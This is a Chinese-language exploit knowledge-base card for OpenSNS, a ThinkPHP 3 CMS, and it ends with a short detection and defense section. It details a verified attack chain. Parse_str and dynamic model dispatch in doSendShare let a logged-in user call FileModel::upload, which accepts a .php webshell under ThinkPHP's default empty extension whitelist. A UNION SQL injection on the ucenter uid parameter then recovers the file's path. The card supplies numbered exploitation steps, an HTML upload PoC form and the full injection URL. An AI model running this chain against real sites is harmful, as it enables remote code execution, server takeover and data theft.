---
id: web-php-rce-opensns-dosendshare-post-query-parse-str-filemodel-upload-webshell
title: OpenSNS 前台 doSendShare 的 POST query 经 parse_str 进 ShareModel::getInfo 的 D(app/model)->method(id) 动态分派：调 Home/FileModel::upload 走 ThinkPHP Upload 默认配置（空 mimes/exts）上传任意后缀 webshell，再用 ucenter uid 注入读 ocenter_file 取回路径
type: scenario
domain: web
path: web/php/rce
technique: opensns-dosendshare-post-query-filemodel-upload-webshell
tags:
- php
- opensns
- thinkphp
- cms
- rce
- file-upload
- parse-str
- model-dispatch
- unrestricted-upload
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1526
  verified_at: '2026-12-22T11:23:35+08:00'
  notes: 已对照原文代码与 EXP 核对：doSendShare 取 POST content/query，parse_str($aQuery,$feed_data) 后 D(Weibo/Share)->getInfo($feed_data)；ShareModel::getInfo 在 app/model/method 非空时执行 D($param[app]./$param[model])->$param[method]($param[id])；app=Home&model=File&method=upload&id= 调 FileModel::upload(空串)，Think\Upload::upload 对空串取 $_FILES，默认 config 的 mimes/exts 为空数组使 checkMime/checkExt 返回 true，saveName 为 uniqid、autoSub 按日期建目录，落盘 ./Uploads/<Y-m-d>/<uniqid>.php 并写入 ocenter_file；ucenter/index/information 的 uid 经 query_user（intval 仅判 0 不转整型）到 getNeedQueryData 的 D()->query 直拼 SQL，按 savename like 0x252e706870（%.php）回显取回路径；PoC 表单与注入 URL 与原文逐字一致。dedup_review 成立：与 sharebox query 变量覆盖到 Schedule assert 的既有卡同为 getInfo 分派原语，但入口（POST doSendShare 需登录 vs GET shareBox 免登录）、sink（FileModel::upload 任意上传 vs assert 代码执行）、PoC 均不同。4 张外链图未下载，卡未依赖图内独有细节。未验证点：PoC 未复跑。
url: /docs/web/php/rce/web-php-rce-opensns-dosendshare-post-query-parse-str-filemodel-upload-webshell/
draft: false
kb_aliases:
- OpenSNS 前台 getshell
- OpenSNS doSendShare 上传
- OpenSNS doSendShare getshell
- ShareModel getInfo FileModel upload
- FileModel upload 任意后缀
- ThinkPHP Upload 默认配置 任意文件上传
- ocenter_file 注入取上传路径
- OpenSNS parse_str feed_data 分派
---

## 一句话结论

OpenSNS（ThinkPHP 3、PHP 5）前台 `Weibo/Share::doSendShare` 把 POST 的 `query` 参数 `parse_str` 成 `$feed_data` 交给 `ShareModel::getInfo`，后者按数组里的 `app/model/method/id` 执行 `D($param['app'].'/'.$param['model'])->$param['method']($param['id'])`；登录后选 `app=Home&model=File&method=upload&id=`（空串）即可调 `Home/FileModel::upload('')`，其内部 `new \Think\Upload($setting,'Local',null)` 使用默认配置（`mimes`、`exts` 均为空数组），`checkMime`/`checkExt` 对空配置直接返回 true，`$_FILES` 中任意后缀文件（含 `.php`）被存为 `./Uploads/<日期>/<uniqid>.php` 并在 `ocenter_file` 表记下 `savepath`/`savename`；再用同 CMS 的 `ucenter/index/information` 的 uid 回显注入按 `savename like '%.php'` 查出 `savepath+savename`，即得 webshell 地址。

## 原理

- **入口**：`Application/Weibo/Controller/ShareController.class.php::doSendShare()`（第 20 行起）：`$aContent = I('post.content','','text'); $aQuery = I('post.query','','text'); parse_str($aQuery,$feed_data);`；content 为空报错，`!is_login()` 报错（需登录），随后 `$new_id = send_weibo($aContent,'share',$feed_data,$feed_data['from']);`，最后 `$info = D('Weibo/Share')->getInfo($feed_data);`。`query` 是 POST 文本，`parse_str` 后整个数组结构可控。
- **动态分派原语**：`Application/Weibo/Model/ShareModel.class.php::getInfo($param)`：`if(!empty($param['app']) && !empty($param['model']) && !empty($param['method'])) { $info = D($param['app'].'/'.$param['model'])->$param['method']($param['id']); }`——类名（app/model）、方法名（method）、唯一实参（id）全部由请求决定。
- **D() 解析规则**：`ThinkPHP/Common/functions.php` 第 616 行 `D($name='',$layer='')`：`$layer = $layer ?: C('DEFAULT_M_LAYER');`，`convention.php` 中 `DEFAULT_M_LAYER => 'Model'`；`parse_res_name($name,$layer)` 拼出 `xxxxModel` 类名，`new $class(basename($name))` 后调用其 public 方法。因此可控的是「某个 xxxModel 类的任一 public 方法 + 单个参数」。
- **落到上传 sink**：`Application/Home/Model/FileModel.class.php::upload($files, $setting, $driver = 'Local', $config = null)`：`$setting['callback'] = array($this,'isFile'); $Upload = new \Think\Upload($setting, $driver, $config); $info = $Upload->upload($files);`。取 `app=Home&model=File&method=upload&id=`（id 为空串）时 `$files=''`、`$setting`/`$config` 未传（null，driver 默认 Local）。
- **$_FILES 直取**：`ThinkPHP/Library/Think/Upload.class.php::upload($files='')` 第 128 行：`if ('' === $files) { $files = $_FILES; }`——不要求特定表单字段名，`$_FILES` 里的上传文件都进入检测循环。
- **默认配置导致白名单放行**：`$config` 为 null 时 Think\Upload 用内置默认 `$config`：`'mimes' => array(), 'maxSize' => 0, 'exts' => array(), 'autoSub' => true, 'subName' => array('date','Y-m-d'), 'rootPath' => './Uploads/', 'savePath' => '', 'saveName' => array('uniqid',''), 'saveExt' => ''`。`check()` 中 `checkMime($file['type'])` 为 `empty($this->config['mimes']) ? true : in_array(strtolower($mime), $this->mimes)` → true；`checkExt($file['ext'])` 为 `empty($this->config['exts']) ? true : in_array(strtolower($ext), $this->exts)` → true。图片严格检测（`getimagesize`）只针对 `gif/jpg/jpeg/bmp/png/swf` 等图片后缀，`php` 不进入该分支。
- **文件名与路径**：`getSaveName` 在 `saveName` 非空时走 `getName(array('uniqid',''), $file['name'])` → `call_user_func_array('uniqid', array(''))`，`saveExt` 为空则沿用原后缀，最终名为 `<uniqid>.php`（uniqid 基于微秒时间，无法爆破）；`autoSub` 为 true 时按 `date('Y-m-d')` 建子目录，落盘 `./Uploads/<Y-m-d>/<uniqid>.php`。
- **路径写入数据库**：`FileModel::upload` 在 `$info` 非空后 `foreach ($info as $key => &$value)`：`if($this->create($value) && ($id = $this->add())) { $value['id'] = $id; }`，把 `savepath`、`savename` 等字段写入 `ocenter_file` 表（原文测试环境表名）。
- **取回路径（回显 SQL 注入）**：`Application/Ucenter/Controller/IndexController.class.php::information($uid = null)` 把 `$uid` 传入 `query_user(array(...), $uid)` → `Application/Common/Model/UserModel.class.php::query_user($pFields = null, $uid = 0)`：`$uid = (intval($uid) != 0 ? $uid : get_uid());`（只判断 intval 是否为 0，取值仍用原始字符串，不转整型）→ `getNeedQueryData($user_data, $fields, $uid)`：`D('')->query('select ... from `{db_prefix}member`,`{db_prefix}ucenter_member` where uid=id and uid={$uid} limit 1')` 把 `$uid` 原样拼进原生 SQL，且结果回显在页面。
- **payload 细节**：`uid/23333 union (select 1,2,concat(savepath,savename),4 from ocenter_file where savename like 0x252e706870 order by id desc limit 0,1)#.html`，其中 `0x252e706870` 是 `%.php` 的十六进制，`#` 注释掉路由后缀 `.html`；回显即 `Uploads/2017-01-20/5881ce0db9438.php` 这类相对路径。

## 触发条件

- 目标为 OpenSNS（ThinkPHP 3、PHP 5）站点，前台可自助注册/登录，`weibo/share/doSendShare` 路由可达；
- 攻击者持有一个已登录的前台账号（`is_login()` 校验）；
- `Application/Home/Model/FileModel.class.php::upload` 存在且未被删除/改写，ThinkPHP `Think\Upload` 未被传入显式 `exts` 白名单（走默认空配置）；
- `ocenter_file` 表存在，且 `ucenter/index/information` 的 uid 注入（`query_user` → `getNeedQueryData`）可用，用于取回上传路径；
- Web 服务器对 `Uploads/` 目录下的 `.php` 正常解析（默认 Apache/IIS+PHP 配置）。

## 利用步骤

1. 注册一个前台账号并登录，拿到会话 Cookie。
2. 构造 multipart/form-data 表单，POST 到 `http://target/index.php?s=/weibo/share/doSendShare.html`：
   - `content=123`
   - `query=app=Home&model=File&method=upload&id=`
   - 文件字段任意（原文用 `file_img`），内容为 webshell 的 `.php` 文件。
3. 提交后：`parse_str` 得到 `$feed_data` → `ShareModel::getInfo` → `D('Home/File')->upload('')` → `Think\Upload::upload('')` 取 `$_FILES` → 默认 `mimes`/`exts` 为空，`checkMime`/`checkExt` 直接 true → 文件保存为 `./Uploads/<Y-m-d>/<uniqid>.php`，并在 `ocenter_file` 记录 `savepath`、`savename`。响应不回显路径。
4. 访问注入 URL 取回路径：`http://target/index.php?s=/ucenter/index/information/uid/23333 union (select 1,2,concat(savepath,savename),4 from ocenter_file where savename like 0x252e706870 order by id desc limit 0,1)#.html`，响应中读到 `Uploads/<日期>/<uniqid>.php`。
5. 访问 `http://target/Uploads/<日期>/<uniqid>.php` 执行 webshell。

## PoC

```html
<html>
<body>
<form action="http://localhost/index.php?s=/weibo/share/doSendShare.html" method="post"
enctype="multipart/form-data">
<label for="file">Filename:</label>
<input type="file" name="file_img" id="file" />
<br />
<input type="text" name="content" value="123" id="1" />
<input type="text" name="query" id="2" value="app=Home&model=File&method=upload&id="/>
<input type="submit" name="submit" value="Submit" />
</form>
</body>
</html>
```

```
# 取回上传路径的回显注入（0x252e706870 = "%.php"）
http://localhost/index.php?s=/ucenter/index/information/uid/23333%20union%20(select%201,2,concat(savepath,savename),4%20from%20ocenter_file%20where%20savename%20like%200x252e706870%20order%20by%20id%20desc%20limit%200,1)%23.html
# 回显示例：Uploads/2017-01-20/5881ce0db9438.php
```

## 变体与关联

- 同一 `ShareModel::getInfo` 的 `D($app.'/'.$model)->$method($id)` 分派原语在另一入口（前台 `?s=weibo/share/shareBox` 的 GET `query`）被用于 `Common/Schedule::runSchedule` + `_validationFieldItem` 的 `assert` 代码执行：[[web-php-rce-opensns-sharebox-query-varcov-arbitrary-model-method-assert]]。两者入口（POST doSendShare 需登录 vs GET shareBox）、sink（Home/FileModel::upload 任意上传 vs Schedule assert RCE）、最终 payload 均不同。
- 路径取回所用的 uid 注入与 [[web-generic-sqli-opensns-ucenter-config-uid-needquery]] 为同一 sink（`query_user` → `getNeedQueryData` 的 `D('')->query()` 原样拼接），该卡「同类入口」已列出 `ucenter/index/information&uid=`；本卡仅把它当作取回上传路径的辅助步骤。
- ThinkPHP Upload「空 exts → checkExt 返回 true」的同族手法：[[web-generic-file-upload-thinkcmfx-ueditor-uploadsetting-null-exts-checkext-bypass]]（`explode` 收数组返回 null 使 `exts` 为空）、[[web-generic-file-upload-php-uploadfile-exts-allowexts-set-ignored]]（`__set` 忽略 `exts` 致白名单为空）。本卡是 `$config=null` 直接使用 Think\Upload 内置默认空数组。
- 变体：`getInfo` 的分派面很宽，`app/model/method/id` 换别的模型 public 方法即换 sink（如 Schedule 的 assert 链）；`id` 作为唯一实参也可传数组（`id[...]=...`）以匹配形参为数组的方法。
- 边界：`doSendShare` 在 `parse_str` 之后有 `is_login()` 校验，未登录不可用；若 `FileModel::upload` 被移除或 `Think\Upload` 显式传入 `exts` 白名单则不成立；`uniqid` 文件名无法爆破，必须依赖 `ocenter_file` 记录（或其它路径泄露）才能定位 webshell。

## 检测与防御

- 检测：POST `weibo/share/doSendShare` 的 `query` 参数中出现 `app=`/`model=`/`method=`/`id=`；`Uploads/` 下出现 `.php` 等可执行后缀文件；`ocenter_file` 表出现 `savename` 以 `.php` 结尾的记录；`ucenter/index/information` 的 `uid` 含 `union`/`select`/`concat`/`#` 等注入特征。
- 防御：在 `ShareModel::getInfo` 中取消按请求动态拼类名/方法名，改为白名单固定 `app/model/method`；`UserModel::query_user` 入口对 `$uid` 强制 `(int)` 并改用参数绑定/数组条件；给 `Think\Upload` 显式设置 `exts`/`mimes` 白名单（非空才校验，空即放行）；上传目录禁止 PHP 解析（`php_flag engine off` 或独立域名）；审计 `FileModel::upload` 这类可被动态分派到的 public 方法；限制前台账号对敏感接口的访问并加 CSRF 校验。
